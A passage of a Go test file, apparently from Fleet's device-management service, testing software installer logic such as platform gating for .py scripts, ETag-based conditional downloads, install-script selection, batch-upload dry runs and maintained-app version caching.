		})
	}
}

// The unix-like exception must not loosen the gate for platforms a script
// package genuinely can't run on.
func TestUninstallPyScriptOnWindowsFails(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return &fleet.Host{
			ID:           1,
			OrbitNodeKey: new("orbit_key"),
			Platform:     "windows",
			TeamID:       new(uint(1)),
		}, nil
	}

	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		return nil, nil
	}

	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			InstallerID:              10,
			Name:                     "script.py",
			Extension:                "py",
			Platform:                 "linux",
			TeamID:                   new(uint(1)),
			TitleID:                  new(uint(100)),
			UninstallScriptContentID: 20,
		}, nil
	}
	mockSoftwarePackagesFromMetadata(ds)

	ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
		return true, nil
	}

	ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
		return nil, nil
	}

	ctx := viewer.NewContext(t.Context(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	err := svc.UninstallSoftwareTitle(ctx, 1, 100)
	require.Error(t, err, ".py uninstall on windows should fail")

	var bre *fleet.BadRequestError
	require.ErrorAs(t, err, &bre, "error should be BadRequestError")
	require.NotNil(t, bre)
	// The message has to name both platforms, the way the install path does.
	require.Contains(t, bre.Message, "can be uninstalled only on macOS and Linux hosts")
	require.False(t, ds.InsertSoftwareUninstallRequestFuncInvoked, "uninstall request should not be created")
}

// .py packages are stored with platform='linux'; the self-service install path
// must still allow them on darwin hosts via the unix-like exception.
func TestSelfServiceInstallPyScriptOnUnixLike(t *testing.T) {
	t.Parallel()

	for _, platform := range []string{"linux", "darwin"} {
		t.Run(platform, func(t *testing.T) {
			t.Parallel()
			ds := new(mock.Store)
			svc := newTestService(t, ds)

			ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
				return &fleet.SoftwareInstaller{
					InstallerID: 10,
					Name:        "script.py",
					Extension:   "py",
					Platform:    "linux",
					TeamID:      new(uint(1)),
					TitleID:     new(uint(100)),
					SelfService: true,
				}, nil
			}
			mockSoftwarePackagesFromMetadata(ds)

			ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
				return true, nil
			}

			ds.ResetNonPolicyInstallAttemptsFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint) error {
				return nil
			}

			ds.InsertSoftwareInstallRequestFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint, opts fleet.HostSoftwareInstallOptions) (string, error) {
				return "install-uuid", nil
			}

			host := &fleet.Host{
				ID:           1,
				OrbitNodeKey: new("orbit_key"),
				Platform:     platform,
				TeamID:       new(uint(1)),
			}

			err := svc.SelfServiceInstallSoftwareTitle(context.Background(), host, 100)
			require.NoError(t, err, ".py self-service install on %s should succeed", platform)
			require.True(t, ds.InsertSoftwareInstallRequestFuncInvoked, "install request should be created")
		})
	}
}

func TestSelfServiceInstallSoftwareTitleAllowsPersonallyEnrolledDevices(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	// Personally-enrolled iOS/iPadOS hosts must reach the install lookup; the
	// BYOD gate that previously short-circuited them is removed in #44007.
	// Returning NotFound from both software-installer and VPP-app lookups makes
	// the code surface the standard "title not available" error — proving we
	// got past the old gate without entangling this test in the install flow.
	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(_ context.Context, _ *uint, _ uint, _ bool) (*fleet.SoftwareInstaller, error) {
		return nil, &notFoundError{}
	}
	// The title has no packages, so the precedence resolver returns none and the flow falls through
	// to the VPP/in-house lookups (both not found) — the same "not available" path as before.
	ds.GetSoftwarePackagesByTeamAndTitleIDFunc = func(_ context.Context, _ *uint, _ uint) ([]*fleet.SoftwareInstaller, error) {
		return nil, nil
	}
	ds.ListHostAppStoreAppVersionsFunc = func(_ context.Context, _ *fleet.Host) (map[uint]*fleet.HostAppStoreAppVersion, error) {
		return map[uint]*fleet.HostAppStoreAppVersion{}, nil
	}
	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(_ context.Context, _ *uint, _ uint) (*fleet.SoftwareInstaller, error) {
		return nil, &notFoundError{}
	}

	for _, platform := range []string{"ios", "ipados"} {
		fakeHost := &fleet.Host{
			Platform: platform,
			MDM: fleet.MDMHostData{
				EnrollmentStatus: ptr.String(string(fleet.MDMEnrollStatusPersonal)),
			},
		}

		err := svc.SelfServiceInstallSoftwareTitle(t.Context(), fakeHost, 1)
		require.Error(t, err, "platform %s", platform)
		require.NotContains(t, err.Error(), fleet.InstallSoftwarePersonalAppleDeviceErrMsg,
			"BYOD gate must no longer block self-service for platform %s", platform)
		require.ErrorContains(t, err, "Software title is not available for install",
			"control flow must reach the standard not-found path for platform %s", platform)
	}
}

func TestConditionalGETBehavior(t *testing.T) {
	t.Parallel()

	content := []byte("#!/bin/bash\necho 'test'\n")
	etag := fmt.Sprintf(`"%x"`, sha256.Sum256(content))

	tests := []struct {
		name          string
		ifNoneMatch   string
		handler       http.HandlerFunc
		expectStatus  int
		expectBodyNil bool
		expectErr     bool
	}{
		{
			name:        "no If-None-Match, normal 200 response",
			ifNoneMatch: "",
			handler: func(w http.ResponseWriter, r *http.Request) {
				assert.Empty(t, r.Header.Get("If-None-Match"))
				w.Header().Set("ETag", etag)
				w.Header().Set("Content-Disposition", `attachment; filename="app.sh"`)
				_, _ = w.Write(content)
			},
			expectStatus:  200,
			expectBodyNil: false,
		},
		{
			name:        "If-None-Match sent, server returns 304",
			ifNoneMatch: etag,
			handler: func(w http.ResponseWriter, r *http.Request) {
				assert.Equal(t, etag, r.Header.Get("If-None-Match"))
				w.WriteHeader(http.StatusNotModified)
			},
			expectStatus:  304,
			expectBodyNil: true,
		},
		{
			name:        "If-None-Match sent, server returns 200 (ETag changed)",
			ifNoneMatch: `"old-etag"`,
			handler: func(w http.ResponseWriter, r *http.Request) {
				assert.Equal(t, `"old-etag"`, r.Header.Get("If-None-Match"))
				w.Header().Set("ETag", etag)
				w.Header().Set("Content-Disposition", `attachment; filename="app.sh"`)
				_, _ = w.Write(content)
			},
			expectStatus:  200,
			expectBodyNil: false,
		},
		{
			name:        "If-None-Match sent, server returns 403",
			ifNoneMatch: etag,
			handler: func(w http.ResponseWriter, r *http.Request) {
				w.WriteHeader(http.StatusForbidden)
			},
			expectStatus: 0,
			expectErr:    true,
		},
		{
			name:        "If-None-Match sent, server returns 500",
			ifNoneMatch: etag,
			handler: func(w http.ResponseWriter, r *http.Request) {
				w.WriteHeader(http.StatusInternalServerError)
			},
			expectStatus: 0,
			expectErr:    true,
		},
		{
			name:        "If-None-Match with S3 multipart ETag",
			ifNoneMatch: `"8fabd6dcf50afffcafbd5c1dbc5f49a4-20"`,
			handler: func(w http.ResponseWriter, r *http.Request) {
				assert.Equal(t, `"8fabd6dcf50afffcafbd5c1dbc5f49a4-20"`, r.Header.Get("If-None-Match"))
				w.WriteHeader(http.StatusNotModified)
			},
			expectStatus:  304,
			expectBodyNil: true,
		},
		{
			name:        "server returns no ETag, normal download",
			ifNoneMatch: "",
			handler: func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Disposition", `attachment; filename="app.sh"`)
				_, _ = w.Write(content)
			},
			expectStatus:  200,
			expectBodyNil: false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			srv := httptest.NewServer(tt.handler)
			t.Cleanup(srv.Close)

			const maxSize = 512 * 1024 * 1024 // 512 MiB, generous for test payloads
			resp, tfr, err := downloadInstallerURL(t.Context(), srv.URL+"/test.sh", tt.ifNoneMatch, maxSize)
			if tt.expectErr {
				require.Error(t, err)
				return
			}
			require.NoError(t, err)

			assert.Equal(t, tt.expectStatus, resp.StatusCode)
			if tt.expectBodyNil {
				assert.Nil(t, tfr)
			} else {
				require.NotNil(t, tfr)
				t.Cleanup(func() { tfr.Close() })
			}
		})
	}
}

func TestValidETag(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name  string
		input string
		valid bool
	}{
		{"strong ETag", `"abc123"`, true},
		{"weak ETag rejected", `W/"abc123"`, false},
		{"empty quotes", `""`, true},
		{"S3 multipart", `"8fabd6dcf50afffcafbd5c1dbc5f49a4-20"`, true},
		{"unquoted", `abc123`, false},
		{"single quote", `"`, false},
		{"empty string", ``, false},
		{"missing closing quote", `"abc`, false},
		{"control char (newline)", "\"abc\n\"", false},
		{"control char (carriage return)", "\"abc\r\"", false},
		{"control char (null)", "\"abc\x00\"", false},
		{"DEL character", "\"abc\x7f\"", false},
		{"tab rejected per RFC 7232", "\"abc\t123\"", false},
		{"inner double-quote rejected", `"abc"def"`, false},
		{"inner space rejected per RFC 7232", `"abc def"`, false},
		{"weak prefix unquoted inner", `W/abc123`, false},
		{"oversized (>512)", `"` + strings.Repeat("a", 512) + `"`, false},
		{"exactly 511 bytes", `"` + strings.Repeat("a", 509) + `"`, true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, tt.valid, validETag(tt.input))
		})
	}
}

func TestGetInstallScript(t *testing.T) {
	t.Parallel()

	defaultPkgScript := file.GetInstallScript("pkg")
	defaultDebScript := file.GetInstallScript("deb")
	fleetdScript := file.InstallPkgFleetdScript
	customScript := "#!/bin/sh\necho custom"

	tests := []struct {
		name       string
		extension  string
		packageIDs []string
		current    string
		expected   string
	}{
		{
			name:       "fleetd pkg returns fleetd script",
			extension:  "pkg",
			packageIDs: []string{"com.fleetdm.orbit.base.pkg"},
			current:    "",
			expected:   fleetdScript,
		},
		{
			name:       "fleetd pkg overrides default script",
			extension:  "pkg",
			packageIDs: []string{"com.fleetdm.orbit.base.pkg"},
			current:    defaultPkgScript,
			expected:   fleetdScript,
		},
		{
			name:       "fleetd pkg overrides custom script",
			extension:  "pkg",
			packageIDs: []string{"com.fleetdm.orbit.base.pkg"},
			current:    customScript,
			expected:   fleetdScript,
		},
		{
			name:       "non-fleetd pkg returns default script",
			extension:  "pkg",
			packageIDs: []string{"com.example.app"},
			current:    "",
			expected:   defaultPkgScript,
		},
		{
			name:       "non-fleetd pkg preserves custom script",
			extension:  "pkg",
			packageIDs: []string{"com.example.app"},
			current:    customScript,
			expected:   customScript,
		},
		{
			name:       "deb returns default script",
			extension:  "deb",
			packageIDs: []string{"some-package"},
			current:    "",
			expected:   defaultDebScript,
		},
		{
			name:       "deb preserves custom script",
			extension:  "deb",
			packageIDs: []string{"some-package"},
			current:    customScript,
			expected:   customScript,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := getInstallScript(tt.extension, tt.packageIDs, tt.current)
			require.Equal(t, tt.expected, result)
		})
	}
}

func TestBatchSetSoftwareInstallersDryRunEmptyShortCircuit(t *testing.T) {
	t.Parallel()

	// keyValueStore mock that fails the test if any redis call happens
	// The short-circuit must return before touching redis or spawning the goroutine.
	kvs := &redismock.KeyValueStore{
		SetFunc: func(ctx context.Context, key string, value string, expireTime time.Duration) error {
			t.Errorf("unexpected keyValueStore.Set call: key=%s", key)
			return nil
		},
		GetFunc: func(ctx context.Context, key string) (*string, error) {
			t.Errorf("unexpected keyValueStore.Get call: key=%s", key)
			return nil, nil
		},
	}

	ds := new(mock.Store)
	ds.TeamByNameFunc = func(ctx context.Context, name string) (*fleet.Team, error) {
		return &fleet.Team{ID: 1, Name: name}, nil
	}
	// The team has no installers, so the empty-payload dry run has nothing to
	// report as pending deletion and must short-circuit.
	ds.GetSoftwareInstallersPendingDeletionFunc = func(ctx context.Context, tmID *uint, incoming []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
		return nil, nil
	}

	svc := newTestService(t, ds)
	svc.keyValueStore = kvs
	svc.logger = slog.New(slog.NewTextHandler(io.Discard, nil))

	ctx := viewer.NewContext(context.Background(), viewer.Viewer{
		User: &fleet.User{GlobalRole: ptr.String(fleet.RoleAdmin)},
	})

	// Cover both the team-scoped (tmName != "") and no-team (tmName == "") paths.
	// The customer's reported failure mode in #42607 was on the global / no-team
	// endpoint, which skips the TeamByName lookup entirely and flows straight
	// to the short-circuit.
	cases := []struct {
		name             string
		tmName           string
		payloads         []*fleet.SoftwareInstallerPayload
		expectTeamLookup bool
	}{
		{"team scoped, nil payloads", "TestEmpty", nil, true},
		{"team scoped, empty payloads", "TestEmpty", []*fleet.SoftwareInstallerPayload{}, true},
		{"no team, nil payloads", "", nil, false},
		{"no team, empty payloads", "", []*fleet.SoftwareInstallerPayload{}, false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			kvs.SetFuncInvoked = false
			kvs.GetFuncInvoked = false
			ds.TeamByNameFuncInvoked = false
			ds.GetSoftwareInstallersPendingDeletionFuncInvoked = false

			requestUUID, err := svc.BatchSetSoftwareInstallers(ctx, c.tmName, c.payloads, true)
			require.NoError(t, err)
			require.Empty(t, requestUUID, "dry-run + empty payload should return empty request_uuid")
			require.False(t, kvs.SetFuncInvoked, "keyValueStore.Set must not be called")
			require.False(t, kvs.GetFuncInvoked, "keyValueStore.Get must not be called")
			require.Equal(t, c.expectTeamLookup, ds.TeamByNameFuncInvoked,
				"TeamByName should only be called when tmName != \"\"")
			require.True(t, ds.GetSoftwareInstallersPendingDeletionFuncInvoked,
				"the short-circuit must check for installers pending deletion")
		})
	}
}

func TestBatchSetSoftwareInstallersDryRunNewFleet(t *testing.T) {
	t.Parallel()

	kvs := &redismock.KeyValueStore{
		SetFunc: func(ctx context.Context, key string, value string, expireTime time.Duration) error {
			t.Errorf("unexpected keyValueStore.Set call: key=%s", key)
			return nil
		},
	}

	ds := new(mock.Store)
	ds.TeamByNameFunc = func(ctx context.Context, name string) (*fleet.Team, error) {
		return nil, &notFoundError{}
	}
	ds.GetMaintainedAppBySlugFunc = func(ctx context.Context, slug string, teamID *uint) (*fleet.MaintainedApp, error) {
		return nil, &notFoundError{}
	}
	// A nil team ID means Unassigned, so a fleet that doesn't exist yet must never
	// be checked against Unassigned's installers or categories.
	ds.GetSoftwareInstallersPendingDeletionFunc = func(ctx context.Context, tmID *uint, incoming []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
		return nil, nil
	}
	ds.ListSoftwareCategoriesFunc = func(ctx context.Context, teamID uint) ([]fleet.SoftwareCategory, error) {
		return nil, nil
	}

	svc := newTestService(t, ds)
	svc.keyValueStore = kvs
	svc.logger = slog.New(slog.NewTextHandler(io.Discard, nil))

	ctx := viewer.NewContext(t.Context(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	cases := []struct {
		name     string
		payloads []*fleet.SoftwareInstallerPayload
		wantErr  string
	}{
		{"unknown Fleet-maintained app", []*fleet.SoftwareInstallerPayload{{Slug: new("not-a-real-app/darwin")}}, "isn't a supported Fleet-maintained app"},
		{"invalid URL", []*fleet.SoftwareInstallerPayload{{URL: "not a url"}}, `URL ("not a url") is invalid`},
		{"always_download with hash", []*fleet.SoftwareInstallerPayload{{URL: "https://example.com/app.pkg", SHA256: "abc", AlwaysDownload: true}}, "cannot be used with 'hash_sha256'"},
		{"valid payload", []*fleet.SoftwareInstallerPayload{{URL: "https://example.com/app.pkg", Categories: optjson.SetSlice([]string{"Browsers"})}}, ""},
		{"empty payload", nil, ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			ds.GetSoftwareInstallersPendingDeletionFuncInvoked = false
			ds.ListSoftwareCategoriesFuncInvoked = false

			requestUUID, err := svc.BatchSetSoftwareInstallers(ctx, "New fleet", c.payloads, true)
			if c.wantErr != "" {
				require.ErrorContains(t, err, c.wantErr)
			} else {
				require.NoError(t, err)
			}
			require.Empty(t, requestUUID)
			require.False(t, ds.GetSoftwareInstallersPendingDeletionFuncInvoked, "must not list Unassigned's installers")
			require.False(t, ds.ListSoftwareCategoriesFuncInvoked, "must not list Unassigned's categories")
		})
	}

	t.Run("real run still fails", func(t *testing.T) {
		_, err := svc.BatchSetSoftwareInstallers(ctx, "New fleet", nil, false)
		require.True(t, fleet.IsNotFound(err))
	})

	t.Run("fleet-scoped user can't validate for a new fleet", func(t *testing.T) {
		teamCtx := viewer.NewContext(t.Context(), viewer.Viewer{
			User: &fleet.User{Teams: []fleet.UserTeam{{ID: 1, Role: fleet.RoleAdmin}}},
		})
		_, err := svc.BatchSetSoftwareInstallers(teamCtx, "New fleet", nil, true)
		checkAuthErr(t, true, err)
	})
}

func TestSelfServiceInstallAllSoftwareTitles(t *testing.T) {
	ctx := t.Context()
	host := &fleet.Host{ID: 1, Platform: "darwin"}

	// Each field injects a failure at one point of the flow; a nil field means that
	// step succeeds. The zero value drives two successful package installs.
	type failures struct {
		getTitles    error // GetSoftwareTitlesForInstallAll
		installTitle error // the per-title install (SelfServiceInstallSoftwareTitle)
		newActivity  error // the roll-up activity
	}

	setup := func(fail failures) (*Service, *strings.Builder) {
		ds := new(mock.Store)
		ds.GetSoftwareTitlesForInstallAllFunc = func(ctx context.Context, host *fleet.Host, categoryID *uint, matchQuery string) ([]*fleet.HostSoftwareWithInstaller, *string, error) {
			if fail.getTitles != nil {
				return nil, nil, fail.getTitles
			}
			return []*fleet.HostSoftwareWithInstaller{{ID: 10}, {ID: 11}}, nil, nil
		}
		ds.ListHostAppStoreAppVersionsFunc = func(ctx context.Context, host *fleet.Host) (map[uint]*fleet.HostAppStoreAppVersion, error) {
			return map[uint]*fleet.HostAppStoreAppVersion{}, nil
		}
		ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
			if fail.installTitle != nil {
				return nil, fail.installTitle
			}
			return &fleet.SoftwareInstaller{InstallerID: 1, SelfService: true, Name: "foo.pkg"}, nil
		}
		// The per-title self-service install now resolves the package via the precedence resolver,
		// so the per-title failure injection lives on this read.
		ds.GetSoftwarePackagesByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) ([]*fleet.SoftwareInstaller, error) {
			if fail.installTitle != nil {
				return nil, fail.installTitle
			}
			return []*fleet.SoftwareInstaller{{InstallerID: 1, SelfService: true, Name: "foo.pkg"}}, nil
		}
		ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID uint, hostID uint) (bool, error) {
			return true, nil
		}
		ds.ResetNonPolicyInstallAttemptsFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint) error {
			return nil
		}
		ds.InsertSoftwareInstallRequestFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint, opts fleet.HostSoftwareInstallOptions) (string, error) {
			return "exec-uuid", nil
		}
		svc, baseSvc := newTestServiceWithMock(t, ds)
		baseSvc.NewActivityFunc = func(ctx context.Context, user *fleet.User, activity fleet.ActivityDetails) error {
			return fail.newActivity
		}
		var logs strings.Builder
		svc.logger = slog.New(slog.NewTextHandler(&logs, nil))
		return svc, &logs
	}

	t.Run("returns the error when listing titles fails", func(t *testing.T) {
		svc, _ := setup(failures{getTitles: errors.New("boom")})
		err := svc.SelfServiceInstallAllSoftwareTitles(ctx, host, nil, "")
		require.ErrorContains(t, err, "get software titles for install all")
	})

	t.Run("logs per-title failures and continues instead of aborting the batch", func(t *testing.T) {
		svc, logs := setup(failures{installTitle: errors.New("lookup failed")})
		err := svc.SelfServiceInstallAllSoftwareTitles(ctx, host, nil, "")
		require.NoError(t, err) // a per-title failure is logged, not returned
		// both titles were attempted (the loop continued past the first failure) and logged
		require.Contains(t, logs.String(), "title_id=10")
		require.Contains(t, logs.String(), "title_id=11")
	})

	t.Run("returns the error when the roll-up activity fails", func(t *testing.T) {
		svc, _ := setup(failures{newActivity: errors.New("activity failed")})
		err := svc.SelfServiceInstallAllSoftwareTitles(ctx, host, nil, "")
		require.ErrorContains(t, err, "creating installed all self-service software activity")
	})

	t.Run("passes the match query through to the datastore", func(t *testing.T) {
		var seenMatch string
		ds := new(mock.Store)
		ds.GetSoftwareTitlesForInstallAllFunc = func(ctx context.Context, host *fleet.Host, categoryID *uint, matchQuery string) ([]*fleet.HostSoftwareWithInstaller, *string, error) {
			seenMatch = matchQuery
			return nil, nil, nil
		}
		ds.ListHostAppStoreAppVersionsFunc = func(ctx context.Context, host *fleet.Host) (map[uint]*fleet.HostAppStoreAppVersion, error) {
			return map[uint]*fleet.HostAppStoreAppVersion{}, nil
		}
		svc, _ := newTestServiceWithMock(t, ds)
		require.NoError(t, svc.SelfServiceInstallAllSoftwareTitles(ctx, host, nil, "zoom"))
		require.Equal(t, "zoom", seenMatch)
	})
}

// inMemoryKeyValueStore is a thread-safe map-backed KeyValueStore mock for
// tests that need to observe what the batch goroutine writes.
func inMemoryKeyValueStore() (*redismock.KeyValueStore, func(key string) *string) {
	var mu sync.Mutex
	values := make(map[string]string)
	kvs := &redismock.KeyValueStore{
		SetFunc: func(ctx context.Context, key string, value string, expireTime time.Duration) error {
			mu.Lock()
			defer mu.Unlock()
			values[key] = value
			return nil
		},
		GetFunc: func(ctx context.Context, key string) (*string, error) {
			mu.Lock()
			defer mu.Unlock()
			if v, ok := values[key]; ok {
				return &v, nil
			}
			return nil, nil
		},
	}
	get := func(key string) *string {
		mu.Lock()
		defer mu.Unlock()
		if v, ok := values[key]; ok {
			return &v
		}
		return nil
	}
	return kvs, get
}

func TestBatchSetSoftwareInstallersDryRunEmptyReportsDeletions(t *testing.T) {
	t.Parallel()

	kvs, getKey := inMemoryKeyValueStore()

	wouldDelete := []fleet.DeletedSoftwarePackage{
		{TeamID: nil, TitleID: 1, DisplayName: "Cool App"},
		{TeamID: nil, TitleID: 2, DisplayName: "Teammate Tool"},
	}

	ds := new(mock.Store)
	ds.GetSoftwareInstallersPendingDeletionFunc = func(ctx context.Context, tmID *uint, incoming []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
		// assert (not require): this runs on the batch goroutine, where FailNow would misbehave.
		assert.Empty(t, incoming)
		return wouldDelete, nil
	}
	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
		return &fleet.AppConfig{}, nil
	}

	svc := newTestService(t, ds)
	svc.keyValueStore = kvs
	svc.logger = slog.New(slog.NewTextHandler(io.Discard, nil))

	ctx := viewer.NewContext(t.Context(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	// Empty payload + dry run, but the (no-)team has installers: must NOT
	// short-circuit, and must report every installer as pending deletion.
	requestUUID, err := svc.BatchSetSoftwareInstallers(ctx, "", nil, true)
	require.NoError(t, err)
	require.NotEmpty(t, requestUUID, "dry run with installers pending deletion must go through the async path")

	// Wait for the background goroutine to complete the batch.
	require.Eventually(t, func() bool {
		status := getKey(batchSoftwarePrefix + requestUUID)
		return status != nil && *status == batchSetCompleted
	}, 10*time.Second, 50*time.Millisecond, "batch never completed")

	deletedJSON := getKey(batchSoftwarePrefix + requestUUID + batchSoftwareDeletedSuffix)
	require.NotNil(t, deletedJSON, "deleted-packages key must be written before completion")
	var gotDeleted []fleet.DeletedSoftwarePackage
	require.NoError(t, json.Unmarshal([]byte(*deletedJSON), &gotDeleted))
	require.Equal(t, wouldDelete, gotDeleted)

	// The result endpoint returns the deleted packages on the dry-run completed branch.
	result, err := svc.GetBatchSetSoftwareInstallersResult(ctx, "", requestUUID, true)
	require.NoError(t, err)
	require.Equal(t, fleet.BatchSetSoftwareInstallersStatusCompleted, result.Status)
	require.Empty(t, result.Message)
	require.Empty(t, result.Packages)
	require.Equal(t, wouldDelete, result.DeletedPackages)
}

func TestBatchSetSoftwareInstallersSkipsURLValidationForScriptPackages(t *testing.T) {
	t.Parallel()

	ds := new(mock.Store)
	svc := newTestService(t, ds)
	svc.logger = slog.New(slog.NewTextHandler(io.Discard, nil))

	ctx := viewer.NewContext(t.Context(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	// Script only packages use a "script://filename" url to pass the filename,
	// so these should skip url validation
	scriptFilenames := []string{
		"install chatgpt.ps1",
		"my script://app v2.ps1",
		"sub dir/install.ps1",
		`C:\Program Files\install.ps1`,
		"install chatgpt.sh",
		"my script://app v2.sh",
		"sub dir/install.sh",
	}

	for _, name := range scriptFilenames {
		// The trailing "not a url" payload is a tripwire: validation only reaches and
		// rejects it if the script:// payload before it was accepted.
		payloads := []*fleet.SoftwareInstallerPayload{
			{URL: "script://" + name, InstallScript: "echo hi"},
			{URL: "not a url"},
		}
		_, err := svc.BatchSetSoftwareInstallers(ctx, "", payloads, true)
		require.ErrorContains(t, err, `URL ("not a url") is invalid`)
		require.NotContains(t, err.Error(), name)
		require.NotContains(t, err.Error(), "script://")
	}
}

func TestSoftwareBatchUploadFMAVersionCache(t *testing.T) {
	const (
		teamID         = uint(1)
		cachedHash     = "1111111111111111111111111111111111111111111111111111111111111111"
		installerBytes = "installer bytes"
	)
	downloadedHash := fmt.Sprintf("%x", sha256.Sum256([]byte(installerBytes)))

	cases := []struct {
		name          string
		manifestHash  string
		versionExists bool
		cachedHash    string
		bytesInStore  bool
		wantDownload  bool
		wantStorageID string
	}{
		{
			name:          "hashless manifest reuses the cached version",
			manifestHash:  noCheckHash,
			versionExists: true,
			cachedHash:    cachedHash,
			bytesInStore:  true,
			wantStorageID: cachedHash,
		},
		{
			name:          "hashless manifest downloads when the cached bytes are gone",
			manifestHash:  noCheckHash,
			versionExists: true,
			cachedHash:    cachedHash,
			wantDownload:  true,
			wantStorageID: downloadedHash,
		},
		{
			name:          "hashless manifest never adopts a sentinel storage id",
			manifestHash:  noCheckHash,
			versionExists: true,
			cachedHash:    noCheckHash,
			bytesInStore:  true,
			wantDownload:  true,
			wantStorageID: downloadedHash,
		},
		{
			name:          "hashless manifest never adopts an empty storage id",
			manifestHash:  noCheckHash,
			versionExists: true,
			bytesInStore:  true,
			wantDownload:  true,
			wantStorageID: downloadedHash,
		},
		{
			name:          "hashless manifest downloads an uncached version",
			manifestHash:  noCheckHash,
			wantDownload:  true,
			wantStorageID: downloadedHash,
		},
		{
			name:          "hashed manifest reuses the cached version",
			bytesInStore:  true,
			manifestHash:  cachedHash,
			versionExists: true,
			cachedHash:    cachedHash,
			wantStorageID: cachedHash,
		},
		{
			name:          "hashed manifest downloads when the cached bytes are gone",
			manifestHash:  downloadedHash,
			versionExists: true,
			cachedHash:    downloadedHash,
			wantDownload:  true,
			wantStorageID: downloadedHash,
		},
		{
			name:          "hashed manifest downloads a rebuilt version",
			manifestHash:  downloadedHash,
			versionExists: true,
			cachedHash:    cachedHash,
			wantDownload:  true,
			wantStorageID: downloadedHash,
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			var downloads atomic.Int32
			installerSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				downloads.Add(1)
				_, _ = w.Write([]byte(installerBytes))
			}))
			t.Cleanup(installerSrv.Close)

			manifestSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				manifest := ma.FMAManifestFile{
					Versions: []*ma.FMAManifestApp{{
						Version:            "1.0",
						Queries:            ma.FMAQueries{Exists: "SELECT 1 FROM osquery_info;"},
						InstallerURL:       installerSrv.URL + "/zoom.pkg",
						SHA256:             c.manifestHash,
						InstallScriptRef:   "installscript",
						UninstallScriptRef: "uninstallscript",
					}},
					Refs: map[string]string{
						"installscript":   "echo install",
						"uninstallscript": "echo uninstall",
					},
				}
				_ = json.NewEncoder(w).Encode(manifest)
			}))
			t.Cleanup(manifestSrv.Close)
			dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_BASE_URL", manifestSrv.URL, t)
			dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_FALLBACK_BASE_URL", manifestSrv.URL, t)

			ds := new(mock.Store)
			ds.TeamLiteFunc = func(ctx context.Context, tmID uint) (*fleet.TeamLite, error) {
				return &fleet.TeamLite{ID: tmID}, nil
			}
			ds.GetTeamsWithInstallerByHashFunc = func(ctx context.Context, sha256, url string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
				return nil, nil
			}
			ds.HasFMAInstallerVersionFunc = func(ctx context.Context, tmID *uint, fmaID uint, version string) (bool, string, error) {
				return c.versionExists, c.cachedHash, nil
			}
			ds.GetInstallerByTeamAndURLFunc = func(ctx context.Context, tmID *uint, url string) (*fleet.ExistingSoftwareInstaller, error) {
				return nil, nil
			}
			ds.GetSoftwareInstallersPendingDeletionFunc = func(ctx context.Context, tmID *uint, incoming []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
				return nil, nil
			}
			var applied []*fleet.UploadSoftwareInstallerPayload
			ds.BatchSetSoftwareInstallersFunc = func(ctx context.Context, tmID *uint, installers []*fleet.UploadSoftwareInstallerPayload) ([]uint, error) {
				applied = installers
				return nil, nil
			}
			ds.BatchSetInHouseAppsInstallersFunc = func(ctx context.Context, tmID *uint, installers []*fleet.UploadSoftwareInstallerPayload) error {
				return nil
			}
			ds.ReconcileWindowsMaintainedAppSoftwareTitlesFunc = func(ctx context.Context) error { return nil }

			svc := newTestService(t, ds)
			kvs, _ := inMemoryKeyValueStore()
